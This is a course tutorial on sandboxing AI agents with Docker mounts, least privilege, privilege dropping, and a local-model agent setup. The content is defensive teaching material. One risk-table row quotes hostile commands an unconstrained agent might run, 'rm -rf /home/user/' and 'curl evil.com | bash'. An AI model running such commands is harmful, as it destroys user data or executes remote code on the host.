---
layout: textbook
permalink: /Tutorials/FilesystemIsolation
title: 'CS357: Foundations of Artificial Intelligence - Terminal and Filesystem Isolation for Agent Safety'
info:
  coursenum: CS357
  purpose: "To stop handing an agent the master key: scoping what it can read and write so one innocent mistake cannot reach the wrong directory."
  eyebrow: "Tutorial"
tags:
- safety
- filesystem
- isolation
---
## About This Tutorial

An agent that can write to any path is as dangerous as a houseguest handed the master key: one innocent mistake can cause damage that is difficult or impossible to undo.  Isolation exists because agents make *mistakes*; a mistake inside a bounded workspace is recoverable, while one that touches your SSH keys or system binaries may not be.
{: .tb-lede}

**Blast radius** is how much damage one mistake can cause; a well-isolated agent has a small one.  This tutorial develops the UNIX concepts, Docker primitives, and patterns you need to design small-blast-radius deployments.

## Key Concepts

| Term | Plain-English Definition | Where You'll Meet It |
|------|--------------------------|--------------------------|
| **Filesystem** | The hierarchy of directories and files on a computer, from a root (`/`) into paths like `/home/user/projects/` | An agent reading `/workspace/input/data.txt` and writing `/workspace/output/summary.md` |
| **Blast Radius** | The maximum damage one mistake can cause; small means mistakes are contained and recoverable | Write access only to `/workspace/output` is small; access to `/` is unlimited |
| **Principle of Least Privilege** | Every process gets exactly the permissions it needs, no more | Read-only access to one knowledge base instead of read-write access to the whole home folder |
| **Bind Mount** | A Docker feature that makes a host directory visible inside a container, optionally read-only | `-v /home/user/data:/data:ro` |
| **Identity Directory** | A home directory for one agent, holding only its config, memory, logs, and workspace | `/home/user/agents/researcher/`; the writer cannot see inside it |
| **chmod** | The Linux command that changes who may read, write, or enter a file or directory | `chmod 700 /agents/researcher` blocks everyone but the owner |
| **`host.docker.internal`** | A hostname Docker resolves, from inside a container, to the machine the container runs on; `localhost` inside a container means the container | `http://host.docker.internal:11434/v1` reaches your laptop's Ollama |
{: .tb-full}

---

### Before You Start

**What you need:** Docker and a terminal.  The worked example also expects Ollama on your machine, and optionally OpenWebUI in front of it.

**What you will have at the end:** a sandbox whose read and write scope you can state exactly, and a real agent running inside it against your own models.

Take the sections in order and run the code blocks as you go.

---

## Filesystem Access Permissions for Three Agent Configurations

The three configurations run from minimal to dangerous.  Read the Risk Level and Why columns first, then work back to the access rules that produced them.

| Agent Type | Filesystem Access | Network Access | Can Execute Shell? | Risk Level | Why This Risk Level |
|---|---|---|---|---|---|
| **Research Agent** | Read-only bind mount of `/home/user/knowledgebase` only | Outbound HTTPS to a whitelist of domains; everything else blocked | No: registered tool functions only | Low | It can read stale data and answer badly, but it cannot modify files, reach secrets, or install malware |
| **Writer Agent** | Write access to `/workspace/output` only; read-only `/workspace/input` | None: fully air-gapped | No: tool calls only | Low-Medium | A bad output lands in `/workspace/output` for review; it cannot read secrets or send data out |
| **Admin Agent** | Full read-write access to `/` | Unrestricted | Yes: arbitrary shell | Critical | One hallucinated `rm -rf /home/user/` or `curl evil.com \| bash` is unrecoverable; there is no ceiling |
{: .tb-full}

### Questions to Work Through

1.  The Research Agent is "read-only" but still carries a non-trivial risk: it can read stale data.  Explain what stale data means for a knowledge base, and give a scenario where correct-but-outdated information leads a downstream agent to harmful output.
2.  The Admin Agent is "Critical" even though administration seems to need broad access.  Split its tasks into two or more lower-privilege agents that together do the same job.
3.  Why is *no network access* especially important for an LLM-powered writer, beyond least privilege?  What harm does network access enable that an offline program does not?

---

## Setting Up Identity Directories and Running a Constrained Agent

Each agent gets its own **identity directory**: config, memory, logs, and workspace.  Agents that share a home can read each other's state; separate directories stop that.

The session below creates two identity directories and runs each agent with scoped mounts.  The comments explain each security decision, not just the syntax.

<!-- run: id=cs357-tut-terminalfilesystem-1 viz=show -->
```bash

# Create the top-level agents directory under the project root

# mkdir -p creates all parent directories if they do not exist yet
mkdir -p /home/user/projects/myapp/agents

# Create identity directories for each agent

# The curly-brace notation {config,memory,logs,workspace} creates four subdirectories at once

# config = agent's settings, memory = things the agent remembers between runs,

# logs = record of what the agent did, workspace = files the agent is currently working on
mkdir -p /home/user/projects/myapp/agents/researcher/{config,memory,logs,workspace}
mkdir -p /home/user/projects/myapp/agents/writer/{config,memory,logs,workspace}

# Set restrictive permissions so only the owning user can enter these directories

# chmod 700 means: owner can read/write/enter; group members cannot; everyone else cannot

# Without this, any other user on the system could read the agent's memory and logs
chmod 700 /home/user/projects/myapp/agents/researcher
chmod 700 /home/user/projects/myapp/agents/writer

# Create a shared knowledge base that the researcher can read

# chmod 755 means: owner can read/write/enter; everyone else can read and enter (but not write)

# This makes the knowledge base readable by the agent inside Docker, which runs as a different UID
mkdir -p /home/user/projects/myapp/shared/knowledgebase
chmod 755 /home/user/projects/myapp/shared/knowledgebase

# Create an output directory the writer will produce files in

# chmod 750 means: owner can read/write/enter; group members can read and enter; others cannot
mkdir -p /home/user/projects/myapp/shared/output
chmod 750 /home/user/projects/myapp/shared/output

# Run the researcher agent in a Docker container with carefully chosen volume mounts:

# -v .../researcher:/home/agent:rw  -> researcher's own identity dir, read-write (it can save memory/logs)

# -v .../knowledgebase:/data/kb:ro  -> shared knowledge base, READ-ONLY (it cannot change the source docs)

# --network none                    -> no internet access (prevents data exfiltration)

# The writer's identity directory is NOT mounted here; researcher literally cannot see it
docker run --rm \
  -v /home/user/projects/myapp/agents/researcher:/home/agent:rw \
  -v /home/user/projects/myapp/shared/knowledgebase:/data/kb:ro \
  --network none \
  my-researcher-image \
  python agent.py --task "summarize recent papers on RAG retrieval"

# Expected: the agent runs, writes summaries to /home/agent/workspace/, exits cleanly

# Run the writer agent with its own separate set of mounts:

# -v .../writer:/home/agent:rw           -> writer's own identity dir, read-write

# -v .../shared/output:/workspace/output:rw  -> shared output dir, read-write (writer produces files here)

# -v .../researcher/workspace:/workspace/input:ro  -> researcher's OUTPUT only, read-only

# Notice: the writer gets researcher's WORKSPACE (output files), NOT researcher's config or memory
docker run --rm \
  -v /home/user/projects/myapp/agents/writer:/home/agent:rw \
  -v /home/user/projects/myapp/shared/output:/workspace/output:rw \
  -v /home/user/projects/myapp/agents/researcher/workspace:/workspace/input:ro \
  --network none \
  my-writer-image \
  python agent.py --task "draft a 500-word section from the summaries"

# Expected: the agent reads summaries from /workspace/input/, writes a draft to /workspace/output/
```
[Explain this example](https://billjr99.github.io/Ursinus-CS357-Fall2026/viz/?mode=explain#cs357-tut-terminalfilesystem-1) <!-- code-viz link -->

**Before vs. After: What the Agent Can See**

| Path on Host | Researcher Sees It As | Writer Sees It As |
|---|---|---|
| `/home/user/projects/myapp/agents/researcher/` | `/home/agent/` (read-write) | Not visible at all |
| `/home/user/projects/myapp/agents/writer/` | Not visible at all | `/home/agent/` (read-write) |
| `/home/user/projects/myapp/shared/knowledgebase/` | `/data/kb/` (read-only) | Not visible at all |
| `/home/user/projects/myapp/agents/researcher/workspace/` | `/home/agent/workspace/` (read-write) | `/workspace/input/` (read-only) |
| `/home/user/projects/myapp/shared/output/` | Not visible at all | `/workspace/output/` (read-write) |
{: .tb-full}

> **Common Misconception.**  Docker does not isolate what you do not tell it to.  Mounting `/home/user` exposes your SSH keys, browser cookies, and git credentials.  Safety comes from the mounts you choose, not from Docker itself.
{: .tb-pitfall data-title="Common Misconception"}

### Questions to Work Through

{:start="4"}
4.  The writer gets `researcher/workspace` read-only, not the researcher's whole identity directory.  Which files in `config/` and `memory/` should the writer never reach, and why?
5.  The researcher's `logs/` record every run.  What makes them an audit trail, and what two things could you learn from them after a suspicious run?

---

## Docker Volume Mounts - What Can the Agent Touch?

The flag is `-v HOST_PATH:CONTAINER_PATH:FLAGS`.  `:ro` means read-only.  Two students deploy the same agent; their commands differ by one mount.

**Student A** mounts an entire home directory:

<!-- run: id=cs357-tut-terminalfilesystem-2 viz=show -->
```bash

# Student A mounts their ENTIRE home directory into the container

# The agent inside the container sees /home/user, which includes:

#   - SSH private keys at ~/.ssh/id_rsa (used to authenticate to servers)

#   - AWS credentials at ~/.aws/credentials (used to access cloud services)

#   - Git config at ~/.gitconfig (contains name, email, and sometimes tokens)

#   - Every project, download, and document in the home directory
docker run --rm \
  -v /home/user:/home/user \    # <-- THIS is the problem: the entire home is mounted
  my-researcher-image \
  python agent.py
```
[Explain this example](https://billjr99.github.io/Ursinus-CS357-Fall2026/viz/?mode=explain#cs357-tut-terminalfilesystem-2) <!-- code-viz link -->

**Student B** mounts one workspace, read-only:

<!-- run: id=cs357-tut-terminalfilesystem-3 viz=show -->
```bash

# Student B mounts ONLY the researcher's specific workspace directory

# :ro at the end means read-only; even if the agent tries to write, it will get a permission error

# The agent inside the container sees /workspace, which contains ONLY:

#   - The files the researcher was given to work with

#   - Nothing else from the host machine
docker run --rm \
  -v /home/user/agents/researcher:/workspace:ro \    # <-- ONLY the researcher dir, read-only
  my-researcher-image \
  python agent.py
```
[Explain this example](https://billjr99.github.io/Ursinus-CS357-Fall2026/viz/?mode=explain#cs357-tut-terminalfilesystem-3) <!-- code-viz link -->

| Question | Student A: What Actually Happens | Student B: What Actually Happens |
|---|---|---|
| What does the agent see? | `/home/user`, the real home | `/workspace`, one renamed directory |
| Can it read `~/.ssh/id_rsa`? | Yes | No: `.ssh/` does not exist in the container |
| Can it read `~/.aws/credentials`? | Yes | No |
| Can it write what it reads? | Yes: no `:ro` | No: writes fail with "Read-only file system" |
| If it runs `rm -rf /home/user/documents`? | Every file there is deleted | The write fails; nothing changes |
| Blast radius of the worst action? | Unlimited within the home | Zero for writes |
{: .tb-full}

### Questions to Work Through

{:start="6"}
6.  Student A's mount exposes `~/.gitconfig`, which holds a name and email, not a password.  Give a scenario where an agent with read access to it *and* write access to a repository could use it in a way you did not intend.
7.  Student B's read-only mount seems to break the identity-directory pattern, where the agent writes its own logs and memory.  Add a second `-v` flag that gives write access to one subdirectory while the rest stays read-only.

---

## A Worked Example: pi.dev in a Container, Talking to Your Own Models

This section builds a bounded container end to end with a real agent, so you can see what the boundary costs and what it does not.  The agent is [pi](https://pi.dev); the models come from your own machine, so no key leaves your laptop.

### The localhost problem, first

Inside a container, `localhost` means the container, not your laptop.  Ollama listens on your laptop's port 11434, so a containerized agent dialing `http://localhost:11434` is dialing a port where nothing listens.

| Where the agent runs | Ollama | OpenWebUI |
|---|---|---|
| Directly on your laptop | `http://localhost:11434/v1` | `http://localhost:3000/api/v1` |
| Inside a container | `http://host.docker.internal:11434/v1` | `http://host.docker.internal:3000/api/v1` |
{: .tb-full}

Two caveats:

- **On Linux, `host.docker.internal` does not exist unless you ask for it.**  Add `--add-host=host.docker.internal:host-gateway` to `docker run`.  Docker Desktop on macOS and Windows provides it.
- **Ollama listens only on `127.0.0.1` by default.**  Restart it with `OLLAMA_HOST=0.0.0.0 ollama serve` so it accepts the Docker bridge.  Now anything that can route to your machine can use your models, so do this on a trusted network.

> Prove the endpoint from inside the container before touching pi's config: `docker run --rm --add-host=host.docker.internal:host-gateway curlimages/curl -s http://host.docker.internal:11434/v1/models`.  JSON back means the network is fine.
{: .tb-warning data-title="Watch out"}

### The Dockerfile

pi connects to OpenAI-compatible endpoints through **[pi-openai-compat](https://github.com/BillJr99/pi-openai-compat)**, which registers each endpoint as a first-class provider and holds several at once.

<!-- run: id=cs357-tut-terminalfilesystem-5 viz=show -->
```dockerfile
FROM node:20-slim

# git is not optional: every coding agent assumes it, and pi uses it to show
# you changes before it writes anything
RUN apt-get update && apt-get install -y --no-install-recommends git ca-certificates \
    && rm -rf /var/lib/apt/lists/*

# Run as a non-root user. If the agent ever does escape its mount, it should
# land as nobody-in-particular rather than as root on your host's UID 0.
# The node image already has a user, node, with uid 1000, which is the uid
# most Linux and WSL users have. Rename it to agent rather than adding a
# second user at uid 1001, so the agent can write to the folder you mount
# and the files it creates belong to you.
RUN usermod --login agent --move-home --home /home/agent --shell /bin/bash node \
    && groupmod --new-name agent node
USER agent
ENV HOME=/home/agent

# The agent itself. NPM_CONFIG_PREFIX points every global npm install at a
# folder the agent owns, including the one pi runs for its plugin below.
ENV NPM_CONFIG_PREFIX="$HOME/.npm-global"
RUN npm install -g --prefix "$HOME/.npm-global" @mariozechner/pi-coding-agent
ENV PATH="$HOME/.npm-global/bin:$PATH"

# The provider plugin. This must run AFTER USER and HOME are set, or the
# plugin installs into root's home and the agent user never sees it.
RUN pi install npm:@billjr99/pi-openai-compat

WORKDIR /workspace
CMD ["pi"]
```
[Explain this example](https://billjr99.github.io/Ursinus-CS357-Fall2026/viz/?mode=explain#cs357-tut-terminalfilesystem-5) <!-- code-viz link -->

Build it once:

```bash
docker build -t course-pi .
```

> **Why `--prefix`?**  A bare `npm install -g` as a non-root user fails on permissions, and `sudo npm i -g` installs the agent as root.  `NPM_CONFIG_PREFIX` keeps the install in the agent's home, and `pi install` uses the same prefix for its plugin.
{: .tb-pitfall data-title="Common Misconception"}

### Running it with a boundary you chose

<!-- run: id=cs357-tut-terminalfilesystem-6 viz=show -->
```bash
# Create the reference folder first, so Docker does not create it as root
mkdir -p "$HOME/agents/knowledgebase"

docker run -it --rm \
  --add-host=host.docker.internal:host-gateway \
  -v "$PWD:/workspace:rw" \
  -v "$HOME/agents/knowledgebase:/reference:ro" \
  -v pi-config:/home/agent/.config \
  --cap-drop ALL --security-opt no-new-privileges \
  course-pi
```
[Explain this example](https://billjr99.github.io/Ursinus-CS357-Fall2026/viz/?mode=explain#cs357-tut-terminalfilesystem-6) <!-- code-viz link -->

Read that as decisions: `$PWD` and nothing above it is writable, so launch from a project directory, never `~`.  `/reference` is read-only.  `--cap-drop ALL` and `--security-opt no-new-privileges` remove capabilities.  The named volume `pi-config` is the one exception to `--rm`: it survives so you do not re-register providers, and it holds credentials, so treat it as a volume you can inspect and delete, not a bind mount into `~/.config`.

> No `-v $HOME:/home/agent`, no `-e OPENAI_API_KEY`, no `-e ANTHROPIC_API_KEY`.  The model is across `host.docker.internal`, on hardware you own.
{: .tb-key data-title="Why this matters"}

### Connecting to OpenWebUI and Ollama at the same time

Inside pi, run `/compat-login` once per endpoint.  For Ollama choose *Ollama (local, keyless)* and replace the offered `http://localhost:11434/v1` with `http://host.docker.internal:11434/v1`.  For OpenWebUI choose *Custom*, use `http://host.docker.internal:3000/api/v1`, and mint a key under *Settings -> Account -> API Keys*.

| | Straight to Ollama | Through OpenWebUI |
|---|---|---|
| What you get | The raw models you pulled | Models plus knowledge bases, tools, prompts, per-model settings |
| Auth | None | A key you generate on your own server |
| Fewest moving parts | Yes | No: a bad answer could be the model, the retrieval, or the prompt |
| Use it when | Debugging, benchmarking, honest behavior | You want the agent to inherit your RAG setup |

Keeping both lets you answer "is this the model or my pipeline?" by switching providers and re-asking.

### Baking the configuration into the image

For a lab where many students should get a working agent on first launch, pre-seed the config.  The plugin stores providers in `~/.config/pi-openai-compat/config.json` and re-reads it at session start.

<!-- run: id=cs357-tut-terminalfilesystem-7 viz=show -->
```dockerfile
RUN mkdir -p "$HOME/.config/pi-openai-compat" && \
    printf '%s' '{ \
      "previousModel": null, \
      "providers": { \
        "ollama": { \
          "displayName": "Ollama (local)", \
          "baseUrl": "http://host.docker.internal:11434/v1", \
          "apiKey": null, \
          "cachedModels": [] \
        }, \
        "openwebui": { \
          "displayName": "OpenWebUI", \
          "baseUrl": "http://host.docker.internal:3000/api/v1", \
          "apiKey": null, \
          "cachedModels": [] \
        } \
      } \
    }' > "$HOME/.config/pi-openai-compat/config.json"
```
[Explain this example](https://billjr99.github.io/Ursinus-CS357-Fall2026/viz/?mode=explain#cs357-tut-terminalfilesystem-7) <!-- code-viz link -->

Leave `apiKey` null and let each student supply their own with `/compat-login`.  **Never bake a key into a Dockerfile**: every layer is readable with `docker history`.

### What the boundary actually bought you

| Question | Answer |
|---|---|
| Can pi read your SSH keys? | No: `~/.ssh` was never mounted |
| Can pi read your notes? | Yes, at `/reference`, because you mounted them |
| Can pi change your notes? | No: `:ro` fails at the kernel |
| Can pi edit your project? | Yes, at `/workspace`; audit it with the action log and `git status` |
| Can pi reach the internet? | Yes, unless you add `--network none`, which also cuts off the models |
| If pi runs a destructive command, what is lost? | Uncommitted work in the current project |

The difference from Student A is four flags in a `docker run`.

### Questions to Work Through

{:start="8"}
8.  `OLLAMA_HOST=0.0.0.0` exposes port 11434 to every machine that can route to yours.  What could an attacker on the same network do, and what change restores container access without leaving the port open?

---

## One Script Instead of an Image, and What That Convenience Costs

A single script skips the build but does privileged work on every launch.  Read the third row first.

| | Prebuilt image | Self-contained script |
|---|---|---|
| Setup before first use | `docker build`, once | None |
| Privileged work | At build time, once, on your terms | On every launch |
| Who the agent runs as | The image's `agent` user, never root | Your own uid, after a root setup phase |
| Works with no network | Yes, after the build | No: it reinstalls `apt` and `npm` packages every time |
| Time to a prompt | Seconds | A minute or two |
{: .tb-full}

A stock `node:24-bookworm` image has no `git`, `python3`, or `ripgrep`; installing them needs `apt-get`, which needs root.  An image does that once at build time; a script must do it at run time, every time, then drop the privilege.

> Container root is UID 0 on your host for anything bind-mounted unless you configured user-namespace remapping.  Files created as root come back owned by root, and an escape is a root process.
{: .tb-warning data-title="Watch out"}

Download the file and read along: [run-pi-ollama.sh]({{ site.baseurl }}/files/pi-ollama/run-pi-ollama.sh) (bash) and [run-pi-ollama.ps1]({{ site.baseurl }}/files/pi-ollama/run-pi-ollama.ps1) (PowerShell).  They are the same program; the PowerShell file differs only in syntax.

### What the script decides

Every setting is an overridable shell expansion:

<!-- run: id=cs357-tut-terminalfilesystem-8 viz=show -->
```bash
PROJECT_DIR="${PI_PROJECT_DIR:-$PWD}"
BASE_IMAGE="${PI_BASE_IMAGE:-node:24-bookworm}"
PI_PACKAGE="${PI_PACKAGE:-@earendil-works/pi-coding-agent@0.85.1}"
PI_RUN_AS="${PI_RUN_AS:-user}" # user or root; package bootstrap always runs as root
PI_OLLAMA_MODEL="${PI_OLLAMA_MODEL:-llama3.2}"
PI_OLLAMA_URL="${PI_OLLAMA_URL:-http://host.docker.internal:11434}"
PI_FALLBACK_CONTEXT="${PI_FALLBACK_CONTEXT:-8192}"
PI_MAX_CONTEXT="${PI_MAX_CONTEXT:-0}" # 0: no extra client ceiling
```
[Explain this example](https://billjr99.github.io/Ursinus-CS357-Fall2026/viz/?mode=explain#cs357-tut-terminalfilesystem-8) <!-- code-viz link -->

`PI_PACKAGE` pins an exact version, so "it worked yesterday" stays evidence.  `PI_OLLAMA_URL` is the host-bridge address, not `localhost`; this is the most common way the setup fails.  `PI_FALLBACK_CONTEXT` is an assumption, not a measurement.

### Dropping privileges

The default `PI_RUN_AS=user` runs the agent as your uid after a root install phase.  Opt out only when the agent itself must install system packages:

```bash
PI_RUN_AS=root bash run-pi-ollama.sh
```

```powershell
$env:PI_RUN_AS = "root"; .\run-pi-ollama.ps1
```

<!-- run: id=cs357-tut-terminalfilesystem-9 viz=show -->
```bash
if [[ "$PI_RUN_AS" == user ]]; then
    chown -R "$PI_USER_UID:$PI_USER_GID" "$PI_HOME"
    exec setpriv --reuid="$PI_USER_UID" --regid="$PI_USER_GID" --clear-groups \
        --bounding-set=-all --inh-caps=-all --ambient-caps=-all \
        env HOME="$PI_HOME" PATH="/opt/pi/node_modules/.bin:$PATH" \
        python3 /opt/pi-launcher/launcher.py
fi
```
[Explain this example](https://billjr99.github.io/Ursinus-CS357-Fall2026/viz/?mode=explain#cs357-tut-terminalfilesystem-9) <!-- code-viz link -->

`setpriv` changes the uid and gid, and the three capability flags make it one-way.  Everything before it is still root, including any `apt` or `npm` install script.  Running as a user is a smaller window, not no window.

| Flag | What it prevents | What it does not prevent |
|---|---|---|
| `--security-opt=no-new-privileges` | A process gaining more privilege through setuid | Anything root can already do |
| `--pids-limit=1024` | A fork bomb | One process doing damage slowly |
| `npm install --ignore-scripts` | Package lifecycle hooks running as root | The package misbehaving later |

`--ignore-scripts` is the one students skip; it closes the `postinstall` supply-chain surface.

### The context window

The launcher asks Ollama what it is actually doing before it tells the agent anything:

<!-- run: id=cs357-tut-terminalfilesystem-10 viz=show -->
```python
tags = request_json(base, "/api/tags", timeout=timeout)      # 1. is the model installed?
show = request_json(base, "/api/show", {"model": model}, timeout)  # 2. what is its stated maximum?
request_json(base, "/v1/chat/completions", probe, timeout)   # 3. load it, using the same endpoint pi will
active = active_context(request_json(base, "/api/ps", ...))  # 4. what did the server ACTUALLY allocate?
```
[Explain this example](https://billjr99.github.io/Ursinus-CS357-Fall2026/viz/?mode=explain#cs357-tut-terminalfilesystem-10) <!-- code-viz link -->

Step 4 matters; step 3 forces the load so step 4 has something to report.  A model's advertised maximum and the server's allocation differ, and an agent told 128K when the server gave 4096 fills the window and loses the start of its instructions.  The launcher refuses when the arithmetic does not work out:

```python
def token_budgets(context, config):
    output = min(config["maxOutputTokens"], context // 4)
    reserve = min(context // 2, max(output + 2048, (context * 3) // 8))
    recent = min(config["keepRecentTokens"], context // 8)
    if context < 8192 or output < 1024:
        raise ValueError(f"Detected {context} tokens: too small for this skill. "
                         "Configure a larger context on the Ollama server, then restart.")
    return output, reserve, recent
```

At most a quarter of the window is for the reply, `reserve` triggers compaction while there is still room, and `recent` is what survives compaction verbatim.

> On a stock install this raises `Detected 4096 tokens`.  Fix it with `OLLAMA_CONTEXT_LENGTH=8192 OLLAMA_HOST=0.0.0.0 ollama serve`.  A `num_ctx` baked into the model's Modelfile wins over the variable; check the model, not the server, if it still reports 4096.
{: .tb-practice data-title="Checkpoint"}

`PI_FALLBACK_CONTEXT` is what the launcher assumes when step 4 returns nothing.  An operator assumption is not a measurement; the script says so.

### The skill the launcher insists on

The launcher refuses to start without the orchestration skill:

<!-- run: id=cs357-tut-terminalfilesystem-11 viz=show -->
```python
skill = next((root / path for path in (
    ".agents/skills/small-model-orchestrator",
    ".pi/skills/small-model-orchestrator") if (root / path / "SKILL.md").is_file()), None)
if skill is None:
    raise ValueError("small-model-orchestrator/SKILL.md was not found under .agents/skills or .pi/skills")
```
[Explain this example](https://billjr99.github.io/Ursinus-CS357-Fall2026/viz/?mode=explain#cs357-tut-terminalfilesystem-11) <!-- code-viz link -->

Install it into `.agents/skills/`, the first location it checks and one opencode also reads:

<!-- run: id=cs357-tut-terminalfilesystem-12 viz=show -->
```bash
mkdir -p .agents/skills
curl -fsSL -o smo.skill https://raw.githubusercontent.com/BillJr99/Ursinus-CS357-Fall2026/gh-pages/files/small-model-orchestrator.skill
unzip -q smo.skill -d .agents/skills/ && rm smo.skill
ls .agents/skills/small-model-orchestrator/SKILL.md
```
[Explain this example](https://billjr99.github.io/Ursinus-CS357-Fall2026/viz/?mode=explain#cs357-tut-terminalfilesystem-12) <!-- code-viz link -->

<!-- run: id=cs357-tut-terminalfilesystem-13 viz=show -->
```powershell
New-Item -ItemType Directory -Force -Path .agents\skills | Out-Null
curl.exe -fsSL -o smo.zip https://raw.githubusercontent.com/BillJr99/Ursinus-CS357-Fall2026/gh-pages/files/small-model-orchestrator.skill
Expand-Archive -Path smo.zip -DestinationPath .agents\skills -Force; Remove-Item smo.zip
Get-Item .agents\skills\small-model-orchestrator\SKILL.md
```
[Explain this example](https://billjr99.github.io/Ursinus-CS357-Fall2026/viz/?mode=explain#cs357-tut-terminalfilesystem-13) <!-- code-viz link -->

The PowerShell version downloads under a `.zip` name because `Expand-Archive` insists on that extension.  The bytes are identical either way.

Check the shape, not just that something arrived: `SKILL.md` must sit at `.agents/skills/small-model-orchestrator/SKILL.md`.  Some unzip tools add a folder named after the archive, and the launcher will not find it.

### Surviving the interruption

An extension watches for the two ways a session ends badly and writes a record to disk:

<!-- run: id=cs357-tut-terminalfilesystem-14 viz=show -->
```javascript
pi.on("turn_end", async (event, ctx) => {
  if (["length", "error", "aborted"].includes(event.message?.stopReason)) {
    record(ctx, "interrupted-turn", { stopReason: event.message.stopReason, ... });
    ctx.ui.notify("Interrupted turn recorded. Check disk state before retrying.", "warning");
  }
});

pi.on("session_compact_failed", async (event, ctx) => {
  record(ctx, "compaction-failed", { reason: event.reason, ... });
});
```
[Explain this example](https://billjr99.github.io/Ursinus-CS357-Fall2026/viz/?mode=explain#cs357-tut-terminalfilesystem-14) <!-- code-viz link -->

A `stopReason` of `length` means the model was cut off; check disk state *before* retrying, because a cut-off tool call may still have run.  Sessions live under `<project>/.pi/`, the checkpoint under `<project>/.small-model-orchestrator/`.  `--continue` reopens the last session, `--resume` picks one, and `--recover` starts a fresh session from the durable checkpoint (the right move when the old context was the problem).  `/smo-recover` does the same from inside the agent.

### The rootless alternative

The script's privileged phase can move to build time with a [Dockerfile]({{ site.baseurl }}/files/pi-ollama/Dockerfile), plus [launcher.py]({{ site.baseurl }}/files/pi-ollama/launcher.py) and [recovery.mjs]({{ site.baseurl }}/files/pi-ollama/recovery.mjs), the code the script writes at run time.  Build once:

```bash
docker build -t course-pi-ollama .
```

<!-- run: id=cs357-tut-terminalfilesystem-15 viz=show -->
```bash
docker run --rm -it \
  --user "$(id -u):$(id -g)" \
  --add-host=host.docker.internal:host-gateway \
  --security-opt=no-new-privileges --cap-drop ALL --pids-limit=1024 \
  -v "$PWD:/workspace" -w /workspace \
  -e PI_OLLAMA_MODEL=llama3.2 \
  course-pi-ollama
```
[Explain this example](https://billjr99.github.io/Ursinus-CS357-Fall2026/viz/?mode=explain#cs357-tut-terminalfilesystem-15) <!-- code-viz link -->

<!-- run: id=cs357-tut-terminalfilesystem-16 viz=show -->
```powershell
docker run --rm -it `
  --add-host=host.docker.internal:host-gateway `
  --security-opt=no-new-privileges --cap-drop ALL --pids-limit=1024 `
  -v "${PWD}:/workspace" -w /workspace `
  -e PI_OLLAMA_MODEL=llama3.2 `
  course-pi-ollama
```
[Explain this example](https://billjr99.github.io/Ursinus-CS357-Fall2026/viz/?mode=explain#cs357-tut-terminalfilesystem-16) <!-- code-viz link -->

Three differences: continuation is `\` in bash and a backtick in PowerShell; PowerShell needs `${PWD}` because a bare `$PWD:` reads the colon as part of the name; and `--user` appears only in bash, since Docker Desktop on Windows translates ownership.  An image installed at build time can add `--cap-drop ALL`, which the script cannot.

> All three of this course's container patterns end the same way: the devcontainer ends with `USER student`, the `course-pi` image ends with `USER agent`, and this one too.  A container that runs as root is the exception here, and the exception exists so you can see the reason for the rule.
{: .tb-key data-title="Why this matters"}

The [quickstart README]({{ site.baseurl }}/files/pi-ollama/README.md) collects every command on this page with a troubleshooting table.

### Questions to Work Through

{:start="9"}
9.  The script runs `apt-get` and `npm install` as root on every launch; the image runs them once at build time.  Both execute the same third-party code with full privileges at some point.  What does the image route actually buy, and what property of build time makes it less dangerous?

---

## A Skill That Scaffolds a Small Model

The previous sections put a small model in a box.  This section is the harder half: a 3B model asked for twenty minutes of careful work will lose the thread, and no container fixes that.  The skill is one answer.

- [small-model-orchestrator.skill]({{ site.baseurl }}/files/small-model-orchestrator.skill), the installable archive

A `.skill` file is a zip.  Look inside before you install it:

<!-- run: id=cs357-tut-terminalfilesystem-17 viz=show -->
```bash
curl -fsSL -O https://www.billmongan.com/Ursinus-CS357-Fall2026/files/small-model-orchestrator.skill
unzip -l small-model-orchestrator.skill          # list the contents without extracting
unzip -p small-model-orchestrator.skill small-model-orchestrator/SKILL.md | head -40
```
[Explain this example](https://billjr99.github.io/Ursinus-CS357-Fall2026/viz/?mode=explain#cs357-tut-terminalfilesystem-17) <!-- code-viz link -->

The first lines are what a model sees when deciding whether the skill applies:

<!-- run: id=cs357-tut-terminalfilesystem-18 viz=show -->
```yaml
---
name: small-model-orchestrator
description: Reliability and orchestration protocol for difficult coding, tool-use,
  research, data, document, and mixed tasks, especially with small local or offline
  language models. Use when correctness matters more than latency or token cost and
  the agent should plan progressively, keep an always-current RESUME.md handoff
  checkpoint, version its work with Git, compact context proactively, verify every
  consequential action, diagnose failures, retry and replan, and perform adversarial
  gauntlet review before declaring success.
license: MIT
metadata:
  author: Bill + OpenAI
  version: "0.4.0-platform-agnostic"
  primary-use-case: "local-offline-private-models"
  optimization-target: "maximum-verified-task-success"
---
```
[Explain this example](https://billjr99.github.io/Ursinus-CS357-Fall2026/viz/?mode=explain#cs357-tut-terminalfilesystem-18) <!-- code-viz link -->

Read the description as trigger conditions, not a summary.  A model matching it against "fix the typo in line 4" should decline; against "migrate this schema and verify nothing broke" it should load.

> Reading a downloaded skill before you install it is not optional diligence.  A skill is instruction-based control over an agent that will run commands on your machine, and the agent follows a bad instruction as faithfully as a good one.
{: .tb-warning data-title="Watch out"}

### The problem it is built for

| What you see | What actually happened | Why it is not obvious |
|---|---|---|
| The agent forgets a constraint from twenty turns ago | The context filled and the oldest tokens were dropped | The model does not announce the loss |
| The agent stops mid-sentence or mid-JSON | The output token limit was reached | A truncated tool call looks like a malformed one |
| The agent says it finished, and it did not | Nothing checked the claim | A confident summary reads like a correct one |

> A fluent response, successful command, or generated file is not proof of completion.
{: .tb-key data-title="Why this matters"}

### The three invariants

| Invariant | What it means | Which failure it prevents |
|---|---|---|
| **Handoff-ready at all times** | `RESUME.md` lets a fresh agent with no transcript continue correctly | The checkpoint going stale |
| **Every verified step is a Git checkpoint** | Work can be inspected with `git log` and `git status`, and rolled back | The unversioned delete |
| **Disk beats memory** | After any compaction, trust `RESUME.md`, Git, and fresh reads over recalled file contents | The drifting summary |

### The rules that matter

- **Git is the undo button.**  Local commits on a task branch; never push, merge, rebase, force-update, delete branches, or rewrite history without permission; never commit to the user's branch.  Pre-existing uncommitted changes are snapshotted first.  The task state goes in `.git/info/exclude`: the map must not be versioned with the territory.
- **Never edit from memory.**  Re-read the exact lines immediately before editing.  After the edit, re-read the changed region and run the check that covers it.  A successful edit call is a claim, not evidence.
- **Disk beats memory.**  `RESUME.md` records the objective, constraints, verified progress, evidence, the next action and its verifier, and any operation in flight.  An interrupted mutation is `UNKNOWN` until something independent checks it, never "failed".
- **Evidence is ranked.**  Direct observation and an authoritative test suite beat tests the agent wrote itself; the model asserting it worked is weakest.  Evidence is strong when it fails differently from the thing it tests.
